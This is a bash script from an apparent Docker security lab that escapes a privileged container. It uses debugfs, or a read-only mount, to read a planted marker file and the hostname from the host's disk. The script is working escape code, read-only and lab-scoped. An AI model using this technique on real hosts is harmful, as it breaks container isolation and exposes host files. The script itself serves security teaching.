#!/usr/bin/env bash
# =============================================================================
#  03b — ESCAPE via a PRIVILEGED container (Pillar 2, path A).
#  A privileged container sees the host block devices. We read a host-only file
#  to prove host reach. Primary method is debugfs (reads ext4 directly from the
#  device) — robust because:
#    * inside a container `lsblk` has no FSTYPE (no udev), so fs-type filtering
#      fails; debugfs needs no fs type;
#    * Docker bind-mounts /etc/hostname etc. from the host root device, so a
#      plain `mount` is refused ("already mounted") — debugfs sidesteps that.
#  Non-destructive: reads only. `--write` is intentionally NOT supported here
#  because writing to the live-mounted host fs via debugfs can corrupt it.
#       bash escape-privileged.sh
#  Run INSIDE dsl-privileged.  LAB ONLY.
# =============================================================================
set -uo pipefail
MARKER="DOCKER-SEC-LAB host proof"
RESULT="INCONCLUSIVE"
MNT=/mnt/hostfs
msg(){ printf '\033[1;31m[escape]\033[0m %s\n' "$*"; }
cleanup(){ mountpoint -q "$MNT" 2>/dev/null && umount "$MNT" 2>/dev/null || true; }
trap cleanup EXIT

caphex=$(grep -i '^CapEff' /proc/self/status | awk '{print $2}')
if [ -z "$caphex" ] || ! (( 0x$caphex & (1 << 21) )); then
  msg "No CAP_SYS_ADMIN (CapEff=${caphex:-?}). This path needs --privileged/SYS_ADMIN."
  echo "RESULT: NOT_APPLICABLE"; exit 1
fi
msg "CAP_SYS_ADMIN confirmed (CapEff=$caphex). Host block devices visible:"
command -v lsblk >/dev/null 2>&1 && lsblk -rpno NAME,SIZE,TYPE 2>/dev/null | sed 's/^/   /'

host_dev=""
out=""
# 1) debugfs: read the marker straight off each candidate partition/LV.
if command -v debugfs >/dev/null 2>&1; then
  while read -r dev type; do
    case "$type" in part|lvm|crypt) : ;; *) continue;; esac
    data=$(debugfs -R "cat /root/HOST_PROOF.txt" "$dev" 2>/dev/null)
    if printf '%s' "$data" | grep -q "$MARKER"; then
      host_dev="$dev"; out="$data"; break
    fi
  done < <(lsblk -rpno NAME,TYPE 2>/dev/null)
fi

# 2) fallback: try a read-only mount (works if the device isn't already in use).
if [ -z "$host_dev" ]; then
  mkdir -p "$MNT"
  while read -r dev type; do
    case "$type" in part|lvm|crypt) : ;; *) continue;; esac
    if mount -o ro "$dev" "$MNT" 2>/dev/null; then
      if [ -f "$MNT/root/HOST_PROOF.txt" ]; then host_dev="$dev"; out=$(cat "$MNT/root/HOST_PROOF.txt"); break; fi
      umount "$MNT" 2>/dev/null || true
    fi
  done < <(lsblk -rpno NAME,TYPE 2>/dev/null)
fi

if [ -z "$host_dev" ]; then
  msg "Could not read the host marker (debugfs/mount both failed)."
  echo "RESULT: $RESULT"; exit 2
fi

echo "---------------- HOST PROOF (read-only, via ${host_dev}) ----------------"
echo "host hostname : $(debugfs -R 'cat /etc/hostname' "$host_dev" 2>/dev/null | tr -d '\n')"
echo "host marker   : $out"
echo "-----------------------------------------------------------------------"
RESULT="SUCCESS"
msg "ESCAPE $RESULT: read a host-only file from inside a privileged container ($host_dev)."
echo "RESULT: $RESULT"
